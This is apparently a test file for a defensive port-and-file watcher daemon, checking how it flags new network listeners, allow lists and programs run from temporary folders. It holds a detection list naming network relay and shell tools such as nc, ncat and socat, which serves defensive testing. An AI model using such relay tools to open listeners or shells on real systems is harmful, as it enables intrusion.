#!/usr/bin/env python3
"""T-0079: nyxus-shieldd, the live guardian (docs/SHIELD-DAEMON.md).

  1. listening ports: a new one on the network is an alert; this computer only, allowed, expected and browser ones are not
  2. files that start with your session: new, changed, harmful, switched off, put back
  3. USB devices: an unfamiliar keyboard or drive, a known one that grew a keyboard, a locked screen, Travel Mode
  4. Downloads: double extensions, disguises, launchers, scripts that pipe the internet into a shell, programs; ordinary
     files stay quiet, nothing is ever moved or deleted, and ClamAV only when it is switched on
  5. reading shell code: a table of what is and is not harmful, and files made to make it slow
  6. events.jsonl, state.json, the allow list, acknowledging, and every spelling of the command line
  7. the same thing is shown once, a flood is one notification, a big alert is not hidden by small ones
  8. settings: a damaged file never switches a watcher off
  9. it can only watch: the programs it may start, no network code, nothing deleted, no process stopped but its own; and
     the kernel holds it to that (Landlock, no_new_privs), whatever a hostile file or a broken scanner tries
 10. it agrees with nyxus-shield, and understands what that really prints
 11. the real daemon, in a scratch home: small, quiet, quick, one at a time, stops cleanly, survives a damaged memory
 12. the document says what the tool does, and nothing here is about one particular computer

Nothing real is read or touched: a scratch home, a folder that stands in for /proc and /sys, and stand-ins for notify-send,
systemctl, nyxus-shield and ClamAV. Part 11 also opens a real port, in a network namespace of its own that has no way out;
where that is not allowed it says so and the rest still counts.

Run: PYTHONDONTWRITEBYTECODE=1 python3 -B tests/test_shield_daemon.py     (exit 0 = PASS)
"""
import ast, contextlib, importlib.machinery, importlib.util, io, ipaddress, json, os, pathlib, pwd, random, re, shlex, shutil, signal
import socket, stat, subprocess, sys, tempfile, time, traceback

repo = pathlib.Path(__file__).resolve().parent.parent
TOOL = repo / "bin/nyxus-shieldd"
DOC = repo / "docs/SHIELD-DAEMON.md"
MINE = [TOOL, DOC, pathlib.Path(__file__).resolve()]
bad = 0


def ok(cond, msg):
    global bad
    print(("  ok   " if cond else "FAIL ") + msg, flush=True)
    if not cond:
        bad += 1


sys.dont_write_bytecode = True


def said_in(path):
    """What a file says; nothing when it is not there: that is for the check to complain about."""
    return path.read_text(encoding="utf-8") if path.exists() else ""


def module(name, path):
    loader = importlib.machinery.SourceFileLoader(name, str(path))
    m = importlib.util.module_from_spec(importlib.util.spec_from_loader(name, loader))
    loader.exec_module(m)
    return m


def spread(work, jobs):
    """{job: work(job)}, done by four processes at the same time: for work that needs nothing but the processor."""
    jobs, hands, out = list(jobs), [], {}
    for n in range(4):
        r, w = os.pipe()
        pid = os.fork()
        if pid == 0:
            try:
                with open(w, "w") as f:
                    json.dump([work(j) for j in jobs[n::4]], f)
            except BaseException:                              # then its answer is empty, and that ends the tests below
                traceback.print_exc()
            finally:
                os._exit(0)
        os.close(w)
        hands.append((pid, r))
    for n, (pid, r) in enumerate(hands):
        with open(r) as f:
            out.update(zip(jobs[n::4], json.loads(f.read())))
        os.waitpid(pid, 0)
    return out


S = module("nyxus_shieldd", TOOL)
S.load()
SCRATCH = pathlib.Path(os.path.realpath(tempfile.mkdtemp(prefix="shieldd-")))
NOON = 1_781_517_600.0                                         # a Monday in June 2026
ME = os.getuid()
PDF, PNG = b"%PDF-1.7\n1 0 obj\n", b"\x89PNG\r\n\x1a\n" + bytes(64)


# ══ a made-up computer ═══════════════════════════════════════════════════════════════════════════════════════════
class Made(S.System):
    """The tool's own System, on a clock of ours."""
    clock = None

    def now(self):
        return self.clock if self.clock is not None else time.time()

    def pause(self, seconds):
        self.paused = getattr(self, "paused", 0) + seconds

    def hold(self, conf, talks=False):
        """Not here: it cannot be undone, and this process still has to write the next fixture. Parts 9 and 11 test it."""


class Box:
    """A home, a /proc and /sys, and stand-ins for every program the tool may start, in one scratch folder."""

    def __init__(self, name):
        self.dir = SCRATCH / name
        self.home, self.root, self.bin, self.run = (self.dir / x for x in ("home/user", "root", "bin", "run"))
        for d in (self.home / "Downloads", self.home / ".config/nyxus", self.root / "proc/net", self.root / "sys/bus/usb/devices", self.bin, self.run):
            d.mkdir(parents=True)
        self.put(self.root / "proc/sys/net/ipv4/ip_local_port_range", "32768\t60999\n")
        self.env = {"HOME": str(self.home), "XDG_RUNTIME_DIR": str(self.run), "NYXUS_SHIELD_ROOT": str(self.root), "NYXUS_SHIELD_BIN": str(self.bin),
                    "PATH": "/usr/bin:/bin", "DBUS_SESSION_BUS_ADDRESS": "unix:path=/nonexistent", "LANG": "C.UTF-8"}
        # one toast is one write, so two at once do not get mixed up
        self.standin("notify-send", 'u=$(printf "\\037"); all=; for a in "$@"; do all="$all$a$u"; done\nprintf "%s\\036" "$all" >> "${0%/*}/toasts"\n[ ! -e "${0%/*}/mute" ]')
        self.toasts_read = 0
        # the real one asks systemd over a socket, and a process that the kernel holds may not do that: so this one has to write somewhere
        self.standin("systemctl", 'echo "$*" >> "${0%/*}/asked"; [ -e "${0%/*}/travel" ] && echo x > "$XDG_RUNTIME_DIR/reached" && echo active || { echo inactive; exit 3; }')
        self.standin("nyxus-shield", 'echo x >> "${0%/*}/shield-asked"; [ -e "${0%/*}/shield.json" ] && /bin/cat "${0%/*}/shield.json" || exit 1')
        self.sockets, self.pids = [], 100
        self.listen()
        self.sy = Made(self.env)
        self.sy.clock = NOON

    @staticmethod
    def put(path, text, mode=None):
        path = pathlib.Path(path)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(text if isinstance(text, bytes) else text.encode())
        if mode is not None:
            path.chmod(mode)
        return path

    def standin(self, name, body):
        self.put(self.bin / name, "#!/bin/sh\n" + body + "\n", 0o755)

    def listen(self, proto=None, addr="", port=0, program="", exe="", uid=ME, inode=0):
        """Another socket that waits for others (none given: just write the tables)."""
        if proto:
            self.pids += 1
            inode = inode or 5000 + self.pids
            self.sockets.append((proto, addr, port, uid, inode, self.pids))
            if program:
                p = self.root / f"proc/{self.pids}"
                self.put(p / "comm", program[:15] + "\n")
                (p / "fd").mkdir()
                (p / "exe").symlink_to(exe or f"/usr/bin/{program}")
                (p / "fd/3").symlink_to(f"socket:[{inode}]")
        for table in ("tcp", "tcp6", "udp", "udp6"):
            rows = ["  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode"]
            for n, (pr, ad, po, ui, ino, _) in enumerate(self.sockets):
                raw = ipaddress.ip_address(ad).packed
                if pr + ("6" if len(raw) == 16 else "") == table:
                    word = b"".join(raw[i:i + 4][::-1] for i in range(0, len(raw), 4)).hex().upper()
                    rows.append(f"{n:4}: {word}:{po:04X} {'0' * len(word)}:0000 {'0A' if pr == 'tcp' else '07'} 00000000:00000000 00:00000000 00000000 {ui:5}        0 {ino} 1 0 100 0 0 10 0")
            # somebody we are connected to is not somebody who can connect
            rows.append("  99: 1407A8C0:D431 0907A8C0:01BB 01 00000000:00000000 00:00000000 00000000  1000        0 77 1 0 20 4 30 10 -1" if len(table) == 3 else "")
            self.put(self.root / "proc/net" / table, "\n".join(rows) + "\n")
        return inode

    def close(self, port):
        self.sockets = [s for s in self.sockets if s[2] != port]
        self.listen()

    def usb(self, port, ident, label="", *parts, keys=""):
        """Plug a device in. parts: (class, subclass, protocol) of each interface."""
        d = self.root / "sys/bus/usb/devices"
        self.put(d / port / "idVendor", ident[:4] + "\n")
        self.put(d / port / "idProduct", ident[5:] + "\n")
        self.put(d / port / "serial", "SECRET-SERIAL-0042\n")
        if label:
            self.put(d / port / "product", label + "\n")
        for n, (cls, sub, proto) in enumerate(parts):
            for name, v in (("Class", cls), ("SubClass", sub), ("Protocol", proto)):
                self.put(d / f"{port}:1.{n}" / f"bInterface{name}", f"{v:02x}\n")
            if keys:
                self.put(d / f"{port}:1.{n}" / "0003:1234:5678.0001/input/input9/capabilities/key", keys + "\n")

    def unplug(self, port):
        for p in (self.root / "sys/bus/usb/devices").glob(port + "*"):
            shutil.rmtree(p)

    def guardian(self):
        return S.Guardian(self.sy)

    def work(self, do):
        """One piece of work as the daemon does it: a process that reads, then one that only shows what that one found."""
        reads, self.shows = self.guardian(), self.guardian()
        got = do(reads)
        self.shows.send(reads.reply.get("show", []))
        return got

    def look(self, *kinds):
        """One look: [events that are alerts]"""
        self.events = self.work(lambda g: g.look(list(kinds or S.WATCHERS)))
        return [e for e in self.events if e["severity"] != "info"]

    def toasts(self):
        """[(urgency, title, text)] shown since the last time somebody asked."""
        log = self.bin / "toasts"
        new = log.read_bytes()[self.toasts_read:] if log.exists() else b""
        new = new[:new.rfind(b"\036") + 1]
        self.toasts_read += len(new)
        rows = [r.split("\037")[:-1] for r in new.decode().split("\036")[:-1]]
        for r in rows:
            assert r[:2] == ["--app-name", "Nyxus Shield"] and r[2] == "--urgency" and r[6] == "--" and len(r) == 9, r
            assert r[4:6] == ["--icon", "security-low" if r[3] == "critical" else "security-medium"], r                # the red shield is the one called "low"
        return [(r[3], r[7], r[8]) for r in rows]

    def state(self):
        return json.loads((self.home / ".local/state/nyxus/shield/state.json").read_text())

    def cli(self, *args, **env):
        """The tool as a person runs it: (exit code, output, errors)"""
        r = subprocess.run([sys.executable, "-IS", str(TOOL), *args], env={**self.env, **env}, capture_output=True, text=True, timeout=60)
        return r.returncode, r.stdout, r.stderr


def new_box(name, *kinds):
    """A computer that has been looked at once, so what is on it is known."""
    b = Box(name)
    b.look(*kinds)
    b.toasts()
    return b


try:
    # ══ 1 · ports ════════════════════════════════════════════════════════════════════════════════════════════════
    print("\n1  listening ports")
    b = Box("ports")
    b.listen("tcp", "0.0.0.0", 22, uid=0)
    b.listen("tcp", "127.0.0.1", 631, "cupsd")
    b.listen("udp", "0.0.0.0", 5353, "avahi-daemon")
    ok(b.look("ports") == [] and b.toasts() == [], "the first look only learns: nothing is reported, nothing is shown")
    ok(b.state()["watchers"]["ports"]["known"] == 2, "what only this computer can reach is not even learned")

    b.listen("tcp", "0.0.0.0", 8000, "python3")
    got = b.look("ports")
    ok(len(got) == 1 and got[0]["severity"] == "warning" and got[0]["port"] == 8000 and got[0]["program"] == "python3" and got[0]["pid"] == b.pids,
       "a new program on 0.0.0.0 is an alert, with its name, port and process")
    t = b.toasts()
    ok(len(t) == 1 and t[0][0] == "normal" and "python3" in t[0][2] and "port 8000" in t[0][2] and "nyxus-shieldd allow --event " + got[0]["id"] in t[0][2],
       "it is shown once, in words, with the command that allows it")
    ok(any(f"kill {b.pids}" in f for f in got[0]["fix"]), "the steps name the process to close; the tool itself closes nothing")
    ok(b.look("ports") == [] and b.toasts() == [], "while it goes on listening it is not reported again")

    for addr in ("127.0.0.1", "127.0.0.53", "::1", "::ffff:127.0.0.1"):
        b.listen("tcp", addr, 9000, "devserver")
    ok(b.look("ports") == [], "loopback is ignored: 127.x, ::1 and the IPv4 address inside an IPv6 one")
    for n, addr in enumerate(("::", "192.168.7.20", "fe80::1", "2001:db8::5", "10.1.2.3")):
        b.listen("tcp", addr, 9100 + n, "devserver")
        got = b.look("ports")
        ok(len(got) == 1 and got[0]["addresses"] == [addr], f"a listener on {addr} is an alert")
    ok("on the same cable" in [e for e in b.state()["alerts"] if e["port"] == 9102][0]["text"], "a link-local address is described as what it is")
    b.toasts()
    tail = str(ipaddress.ip_address((100 << 24) + (77 << 16) + 5))
    b.listen("tcp", tail, 9200, "devserver")
    ok(b.look("ports") == [], "an address only your own signed-in devices can reach is not an alert (nyxus-shield says the same)")
    b.listen("tcp", "0.0.0.0", 9300, "devserver")
    b.listen("tcp", "::", 9300, "devserver")
    got = b.look("ports")
    ok(len(got) == 1 and got[0]["addresses"] == ["0.0.0.0", "::"], "one program on the IPv4 and IPv6 address of a port is one alert")

    b = new_box("ports-allow", "ports")
    g = b.guardian()
    ok(b.cli("allow", "--port", "8080")[0] == 0 and b.cli("--allow", "--port", "tcp/9999:syncthing")[0] == 0, "allow --port takes a port, and a port with a program")
    b.listen("tcp", "0.0.0.0", 8080, "node")
    b.listen("tcp", "0.0.0.0", 9999, "syncthing")
    ok(b.look("ports") == [], "an allowed port is ignored")
    b.listen("tcp", "192.168.7.20", 9999, "other")
    ok([e["program"] for e in b.look("ports")] == ["other"], "allowed for one program is not allowed for another")
    b.put(b.home / ".config/nyxus/shield.json", '{"allow": {"ports": ["udp/*:game", "7000"]}}')
    b.listen("tcp", "0.0.0.0", 7000, "x1")
    b.listen("udp", "0.0.0.0", 6000, "game")
    ok(b.look("ports") == [], "the allow list in shield.json counts too, and a program can be allowed on every port")
    b.listen("tcp", "0.0.0.0", 6001, "game")
    ok(len(b.look("ports")) == 1, "allowed for UDP is not allowed for TCP")
    b.listen("udp", "0.0.0.0", 41641, uid=0)
    b.listen("udp", "::", 546, uid=0)
    ok(b.look("ports") == [], "the ports every Nyxus computer has open are expected")

    b = new_box("ports-udp", "ports")
    b.listen("udp", "0.0.0.0", 45000, "firefox")
    b.look("ports")
    ok(b.events == [], "the UDP ports a browser opens for a call are not even written down")
    b.listen("udp", "0.0.0.0", 45001, "discord")
    ok(b.look("ports") == [] and [e["severity"] for e in b.events] == ["info"] and b.toasts() == [], "another program's is written down and not shown")
    b.listen("tcp", "0.0.0.0", 45002, "discord")
    ok(len(b.look("ports")) == 1, "a TCP port the kernel handed out is an alert")
    b.close(45002)
    b.look("ports")
    ok(b.state()["alerts"] == [], "a closed port closes its alert")
    b.sy.clock += 7200
    b.listen("tcp", "0.0.0.0", 45999, "discord")
    ev = b.look("ports")
    ok(len(ev) == 1 and b.cli("allow", "--event", ev[0]["id"])[0] == 0, "an alert can be answered by its number")
    b.close(45999)
    b.listen("tcp", "0.0.0.0", 46111, "discord")
    ok(b.look("ports") == [], "a program allowed on a port the kernel hands out is allowed on the next one it gets")
    b.listen("tcp", "0.0.0.0", 46112, "discord", exe=f"{b.home}/.local/share/x/discord")
    ok([e["severity"] for e in b.look("ports")] == ["warning"], "but not a program of the same name from another place")
    b.listen("udp", "2001:db8::5", 4500, "devserver")
    ok([(e["proto"], e["port"], e["addresses"]) for e in b.look("ports")] == [("udp", 4500, ["2001:db8::5"])], "a UDP port on an IPv6 address is an alert")

    b = new_box("ports-odd", "ports")
    for n, (exe, words) in enumerate((("/tmp/x/kworker", "temporary folder"), ("/dev/shm/a", "temporary folder"), (f"{b.home}/.cache/a", "temporary folder"), (f"{b.home}/Downloads/setup", "Downloads folder"),
                                      (f"{b.home}/bin/agent (deleted)", "deleted after it started"))):
        b.listen("tcp", "0.0.0.0", 7100 + n, "kworker", exe=exe)
        got = b.look("ports")
        ok(len(got) == 1 and got[0]["severity"] == "critical" and words in got[0]["text"], f"critical when {words}")
    drive = b.dir / "drive"
    drive.mkdir()
    (b.home / "Downloads").rmdir()
    (b.home / "Downloads").symlink_to(drive)
    b.listen("tcp", "0.0.0.0", 7150, "kworker", exe=f"{drive}/setup")
    ok([(e["severity"], "Downloads folder" in e["text"]) for e in b.look("ports")] == [("critical", True)], "also when Downloads is a link to another drive")
    ok(all(u == "critical" for u, _, _ in b.toasts()), "and shown as critical")
    b.listen("tcp", "0.0.0.0", 7200, "sshd", exe="/usr/bin/sshd (deleted)")
    ok([e["severity"] for e in b.look("ports")] == ["warning"], "a system program whose package was updated is not called deleted")
    b2 = Box("ports-odd-first")
    b2.listen("tcp", "0.0.0.0", 7100, "kworker", exe="/tmp/x/kworker")
    ok([e["severity"] for e in b2.look("ports")] == ["critical"], "one that runs from /tmp is reported even on the first look")

    b = new_box("ports-shield", "ports")
    shield = {"schema": 1, "ok": True, "sockets": [
        {"proto": "tcp", "addr": "0.0.0.0", "iface": "", "port": 5000, "firewall": "blocks it", "expected": False, "unit": "", "process": "web"},
        {"proto": "tcp", "addr": "*", "iface": "", "port": 5001, "firewall": "lets it in", "expected": False, "unit": "smb", "process": ""},
        {"proto": "tcp", "addr": "0.0.0.0", "iface": "", "port": 5002, "firewall": "lets it in", "expected": True, "unit": "", "process": "kdeconnectd"},
        {"proto": "tcp", "addr": "0.0.0.0", "iface": "", "port": 40123, "firewall": "blocks it", "expected": False, "unit": "rpc-statd", "process": ""}]}
    b.put(b.bin / "shield.json", json.dumps(shield))
    b.listen("tcp", "0.0.0.0", 5000, "web")
    got = b.look("ports")
    ok(got[0]["severity"] == "notice" and "firewall keeps them out" in got[0]["text"] and b.toasts()[0][0] == "low", "a port the firewall blocks is a small alert, and says so")
    b.listen("tcp", "::", 5001, uid=0)
    got = b.look("ports")
    ok("smb (a system service)" in got[0]["text"] and "firewall lets them in" in got[0]["text"], "a system service is named by nyxus-shield, whose name an ordinary user cannot read")
    b.listen("tcp", "0.0.0.0", 5002, "kdeconnectd")
    ok(b.look("ports") == [], "what nyxus-shield expects (listeners.allow) is not an alert")
    asked = (b.bin / "shield-asked").read_text().count("x")
    b.look("ports")
    ok((b.bin / "shield-asked").read_text().count("x") == asked, "nyxus-shield is asked only when there is something new")
    b.listen("tcp", "0.0.0.0", 40123, uid=0)
    e = b.look("ports")[0]
    b.cli("allow", "--event", e["id"])
    b.close(40123)
    shield["sockets"][3]["port"] = 40777
    b.put(b.bin / "shield.json", json.dumps(shield))
    b.listen("tcp", "0.0.0.0", 40777, uid=0)
    ok(b.look("ports") == [], "a system service that gets another port at every start is recognised by its name")
    b.put(b.bin / "shield.json", '{"sockets": [3, {"proto": ')
    b.listen("tcp", "0.0.0.0", 5010, "web2")
    ok(len(b.look("ports")) == 1, "a nyxus-shield that answers nonsense changes nothing")

    b = new_box("ports-known", "ports")
    b.listen("tcp", "0.0.0.0", 1716, "kdeconnectd")
    b.cli("allow", "--all")
    b.look("ports")
    b.cli("allow", "--all")
    b.close(1716)
    b.look("ports")
    b.listen("tcp", "0.0.0.0", 1716, "kdeconnectd", exe=f"{b.home}/.local/share/x/kdeconnectd")
    ok(len(b.look("ports")) == 1, "a program that calls itself like a known one, from your own folder, is somebody else")
    b.listen("tcp", "0.0.0.0", 3000, "node")
    b.look("ports")
    b.cli("allow", "--all")
    b.close(3000)
    b.look("ports")
    b.listen("tcp", "0.0.0.0", 3000, "node", exe="/usr/bin/python3.14")
    got = b.look("ports")
    ok(len(got) == 1 and "node (/usr/bin/python3.14) now accepts" in got[0]["text"], "so is a script that calls itself like a known program: the alert names the file that really runs")
    b.cli("allow", "--event", got[0]["id"])
    b.close(3000)
    b.look("ports")
    b.listen("tcp", "0.0.0.0", 3000, "node", exe="/usr/bin/python3.15 (deleted)")
    ok(b.look("ports") == [], "allowed, it stays allowed when an update replaces the interpreter")
    b.listen("tcp", "0.0.0.0", 4444)
    ok("A program that runs as you, but cannot be identified, now accepts" in b.look("ports")[0]["text"], "a program that hides which one it is, is said as that")
    b.listen("tcp", "0.0.0.0", 4445, uid=0)
    ok("A system program now accepts" in b.look("ports")[0]["text"], "and one of the system's own as what it is")
    b.listen("udp", "0.0.0.0", 45010, "firefox", exe="/tmp/x/firefox")
    ok([e["severity"] for e in b.look("ports")] == ["critical"], "a browser that runs from /tmp is not waved through like a browser")
    b.put(b.bin / "travel", "")
    b.listen("tcp", "0.0.0.0", 1800, "web")
    ok([e["severity"] for e in b.look("ports")] == ["critical"], "in Travel Mode a new listener is critical")
    b.listen("udp", "0.0.0.0", 45020, "discord")
    ok(b.look("ports") == [] and [e["severity"] for e in b.events] == ["info"], "but not what every program does for a call")
    shutil.rmtree(b.root / "proc/net")
    b.look("ports")
    w = b.state()
    ok(w["watchers"]["ports"]["ok"] is False and "could not be read" in w["watchers"]["ports"]["note"], "a list that cannot be read is said, not taken for empty")

    b = new_box("ports-words", "ports")
    b.listen("tcp", "192.168.7.20", 8000, "a-rather-long-program-name")
    got = b.look("ports")[0]
    ok(got["text"] == "a-rather-long-p now accepts connections on port 8000 (TCP) from anybody on your network.", "a system program is named without its file, also when its name is longer than what the kernel keeps of it")
    b.listen("tcp", "fe80::1", 8001, "web", exe="/srv/web/run")
    got = b.look("ports")[0]
    ok(got["severity"] == "warning" and got["text"] == "web (/srv/web/run) now accepts connections on port 8001 (TCP) from computers on the same cable or Wi-Fi.", "any other one with it, and elsewhere is not a temporary folder")
    b.listen("tcp", "0.0.0.0", 8002)
    ok("kill" not in "".join(b.look("ports")[0]["fix"]), "when nobody can say which process it is, there is no kill to paste")
    for proto, port, name, why in (("tcp", 45003, "firefox", "a browser that waits for connections"), ("udp", 6002, "firefox", "a browser on a UDP port of its own choice"), ("udp", 6003, "game", "any program on one")):
        b.listen(proto, "0.0.0.0", port, name)
        ok([e["severity"] for e in b.look("ports")] == ["warning"], f"{why} is an alert")
    b.listen("tcp", "0.0.0.0", 8100, "systemd", inode=9001)
    b.listen("tcp", "0.0.0.0", 8100, "sshd", inode=9001)
    ok([e["program"] for e in b.look("ports")] == ["sshd"], "a socket that systemd holds for a service is that service's")
    b.listen("tcp", "0.0.0.0", 8101, "web", inode=9002)
    b.listen("tcp", "0.0.0.0", 8101, "helper", inode=9002)
    ok([e["program"] for e in b.look("ports")] == ["web"], "and one that a program shares with its helper is the program's")

    b = new_box("ports-moment", "ports")
    b.listen("udp", "0.0.0.0", 45030, "discord")
    b.sy.pause = lambda seconds: b.close(45030)
    ok(b.look("ports") == [] and b.events == [], "a UDP port that is gone a second later was a question to the network and no service: not even that is written down")
    del b.sy.pause
    b.sy.paused = 0
    b.listen("tcp", "0.0.0.0", 45031, "web")
    b.look("ports")
    waited = b.sy.paused
    b.listen("udp", "0.0.0.0", 45032, "discord")
    b.look("ports"), b.look("ports")
    ok((waited, b.sy.paused, len(b.events)) == (0, 1, 0), "it waits that second for nothing else, and only once")

    mounted = os.path.ismount
    try:
        os.path.ismount = lambda path: path.startswith("/tmp/.mount_App") or mounted(path)
        b.listen("tcp", "0.0.0.0", 8200, "app", exe="/tmp/.mount_App123/usr/bin/app")
        b.listen("tcp", "0.0.0.0", 8201, "fake", exe="/tmp/.mount_fake/usr/bin/fake")
        got = {e["program"]: e for e in b.look("ports")}
        ok({k: e["severity"] for k, e in got.items()} == {"app": "warning", "fake": "critical"}, "an AppImage runs from a mount of its own, and that is no temporary folder; a folder that is only called like one is")
        b.cli("allow", "--event", got["app"]["id"])
        b.close(8200)
        b.look("ports")
        b.listen("tcp", "0.0.0.0", 8200, "app", exe="/tmp/.mount_App987/usr/bin/app")
        ok(b.look("ports") == [], "allowed, it is known the next time, although that mount has another name every time")
    finally:
        os.path.ismount = mounted

    b = Box("ports-learned")
    b.put(b.bin / "shield.json", json.dumps({"sockets": [{"proto": "tcp", "port": port, "addr": "0.0.0.0", "unit": unit} for port, unit in ((40123, "rpc-statd"), (40777, "rpc-statd"), (40999, "another"), (46000, "app-1.scope"), (46001, "app-2.scope"))]}))
    b.listen("tcp", "0.0.0.0", 3000, "node")
    b.listen("tcp", "0.0.0.0", 3001, "agent", exe=f"{b.home}/bin/agent")
    b.listen("tcp", "0.0.0.0", 3002, "node")
    b.listen("tcp", "0.0.0.0", 3003, uid=0)
    b.listen("tcp", "0.0.0.0", 40123, uid=0)
    b.listen("tcp", "0.0.0.0", 46000, "discord")
    b.look("ports")
    [b.close(port) for port in (3000, 3001, 3002, 3003, 40123, 46000)]
    b.look("ports")
    b.listen("tcp", "0.0.0.0", 3000, "node")
    b.listen("tcp", "0.0.0.0", 40777, uid=0)
    b.listen("tcp", "0.0.0.0", 46001, "discord")
    ok(b.look("ports") == [], "what the first look learned is known when it comes back, on another port too when the kernel hands them out")
    b.listen("tcp", "0.0.0.0", 40999, uid=0)
    got = b.look("ports")
    ok([(e["port"], e["severity"]) for e in got] == [(40999, "warning")] and "another (a system service)" in got[0]["text"] and b.look("ports") == [], "another service on such a port is new, once")
    b.close(3000)
    b.look("ports")
    b.listen("tcp", "0.0.0.0", 3000, "node", exe=f"{b.home}/x/node")
    b.listen("tcp", "0.0.0.0", 3001, "agent", exe=f"{b.home}/bin/agent (deleted)")
    b.listen("tcp", "0.0.0.0", 3002, "python3")
    b.listen("tcp", "0.0.0.0", 3003)
    got = {e["port"]: e["severity"] for e in b.look("ports")}
    ok(got == {3000: "warning", 3001: "critical", 3002: "warning", 3003: "warning"},
       f"so is a program of a known name from another place, one whose file was deleted, another program on a known port, and one of yours where the system's was {got}")

    # python3 looks the same whatever it runs, so on the ports that the kernel hands out one script says nothing about the next (VER-0217)
    py = "/usr/bin/python3.14"
    b = Box("ports-told")
    b.listen("tcp", "0.0.0.0", 40011, "python3", exe=py)
    b.listen("udp", "0.0.0.0", 40012, "python3", exe=py)
    ok(b.look("ports") == [] and b.state()["watchers"]["ports"]["known"] == 2, "a script on a high port at the first look is learned like anything else")
    b.listen("tcp", "0.0.0.0", 47999, "python3", exe=py)
    got, t = b.look("ports"), b.toasts()
    ok([(e["port"], e["severity"], e["pid"]) for e in got] == [(47999, "warning", b.pids)] and len(t) == 1 and "port 47999" in t[0][2], "another script on another high port is an alert, while the first one still runs")
    [b.close(port) for port in (40011, 47999)]
    b.look("ports"), b.toasts()
    b.listen("tcp", "0.0.0.0", 48001, "python3", exe=py)
    b.listen("tcp", "::", 48002, "python3", exe=py)
    got = b.look("ports")
    ok([(e["port"], e["severity"]) for e in got] == [(48001, "warning"), (48002, "warning")] and len(b.toasts()) == 2, "also when that one is gone, and two of them at the same time are two alerts")
    b.close(48002)
    b.look("ports")
    ok([e["port"] for e in b.state()["alerts"]] == [48001], "each is closed when its own port is")
    b.close(40012)
    b.look("ports")
    b.listen("udp", "0.0.0.0", 47998, "python3", exe=py)
    ok(b.look("ports") == [] and [(e["port"], e["severity"]) for e in b.events] == [(47998, "info")] and b.toasts() == [], "on UDP it is written down, like any other program's")
    b.listen("tcp", "0.0.0.0", 40011, "python3", exe="/usr/bin/python3.15 (deleted)")
    ok(b.look("ports") == [], "on the port that was learned it is still known, also when an update replaces python3")

    ok(b.cli("allow", "--event", got[0]["id"])[0] == 0 and [(p["port"], p["program"]) for p in json.loads(b.cli("allow", "--list", "--json")[1])["allowed"]["ports"]] == [(48001, "python3")],
       "allowing an alert about a script allows that port, not every port")
    b.close(48001)
    b.look("ports")
    b.listen("tcp", "0.0.0.0", 48001, "python3", exe=py)
    ok(b.look("ports") == [], "there it is not reported again")
    b.listen("tcp", "0.0.0.0", 48003, "python3", exe=py)
    ok([e["port"] for e in b.look("ports")] == [48003], "on the next one it is")
    b.cli("allow", "--port", "tcp/*:python3")
    b.listen("tcp", "0.0.0.0", 48004, "python3", exe=py)
    ok(b.look("ports") == [] and b.state()["alerts"] == [], "every port has to be asked for in words: allow --port 'tcp/*:python3'")

    # by its file or by its name, whatever the version, and wherever it is installed
    told = [("python3", py), ("python", "/usr/bin/python2.7"), ("agent.py", py), ("discord", py), ("python3", f"{b.home}/.local/share/uv/python/bin/python3.12"), ("python3", "/usr/bin/python3.13 (deleted)"), ("python3", "/opt/app/run"), ("pypy3", "/opt/pypy3/bin/pypy3.11"),
            ("node-MainThread", "/usr/bin/node"), ("npm run dev", "/usr/bin/node"), ("nodejs", ""), ("deno", ""), ("bun", f"{b.home}/.bun/bin/bun"), ("electron", "/usr/lib/electron37/electron"),
            ("bash", ""), ("sh", "/usr/bin/bash"), ("dash", ""), ("ash", "/usr/bin/busybox"), ("zsh", "/usr/bin/zsh-5.9"), ("ksh", "/usr/bin/ksh93"), ("fish", ""), ("tcsh", ""), ("pwsh", "/opt/microsoft/powershell/7/pwsh"),
            ("perl", "/usr/bin/perl5.42.0"), ("ruby", "/usr/bin/ruby3.4"), ("php", ""), ("php-fpm", "/usr/bin/php-fpm8.4"), ("lua5.4", ""), ("luajit", "/usr/bin/luajit-2.1.1795877850"), ("awk", "/usr/bin/gawk"), ("tclsh8.6", ""), ("R", "/usr/lib/R/bin/exec/R"),
            ("java", "/usr/lib/jvm/java-25-openjdk/bin/java"), ("mono", "/usr/bin/mono-sgen"), ("dotnet", "/usr/share/dotnet/dotnet"), ("game.exe", "/usr/bin/wine64-preloader"), ("wineserver", ""), ("beam.smp", "/usr/lib/erlang/erts-16.1/bin/beam.smp"),
            ("nc", "/usr/bin/nc.openbsd"), ("ncat", ""), ("socat", "/usr/bin/socat1"), ("ssh", ""), ("busybox", ""), ("systemd", "/usr/lib/systemd/systemd"), ("systemd-socket-activate", ""), ("ld-linux-x86-64.so.2", "/usr/lib/ld-linux-x86-64.so.2")]
    plain = ["discord", "spotify", "luanti", "ncmpcpp", "shotwell", "javelin", "perlite", "bashful", "nodered", "rubyist", "phpstorm", "qbittorrent", "kdeconnectd", "sshd", "rpc.statd"]
    b = Box("ports-told-all")
    for n, (name, exe) in enumerate(told + [(name, "") for name in plain]):
        b.listen("tcp", "0.0.0.0", 40001 + n, name, exe=exe)
    b.look("ports")
    b.sockets.clear()
    b.look("ports")
    for n, (name, exe) in enumerate(told + [(name, "") for name in plain]):
        b.listen("tcp", "0.0.0.0", 50001 + n, name, exe=exe)
    got = {e["port"] - 50001 for e in b.look("ports")}
    ok(got >= set(range(len(told))), f"so is everything else that does as it is told: {len(told)} shells, languages, runtimes and relays" + "".join(f" [{told[n]} is not]" for n in set(range(len(told))) - got))
    ok(not got - set(range(len(told))), "a program that does one thing is known on every port the kernel hands it, also when its name only begins like one of those" + "".join(f" [{plain[n - len(told)]} is not]" for n in sorted(got) if n >= len(told)))

    b = Box("ports-told-unseen")
    for port in (40011, 47999):
        b.listen("tcp", "0.0.0.0", port, "python3")
        (b.root / f"proc/{b.pids}/exe").unlink()
        got = b.look("ports")
    ok([(e["port"], e["exe"]) for e in got] == [(47999, "")], "and one whose file nobody can see goes by its name")

    b = new_box("ports-poser", "ports")
    row = {"proto": "udp", "addr": "0.0.0.0", "unit": "", "firewall": "unknown", "expected": True, "process": "firefox"}
    b.put(b.bin / "shield.json", json.dumps({"sockets": [{**row, "port": port} for port in (45010, 45011, 45012, 61500, 61501)]}))
    for port, exe, want in ((45010, "/usr/lib/firefox/firefox", []), (45011, py, ["info"]), (45012, "/tmp/x/firefox", ["critical"]), (61500, "/usr/lib/firefox/firefox", []), (61501, py, ["warning"])):
        b.listen("udp", "0.0.0.0", port, "firefox", exe=exe)
        b.look("ports")
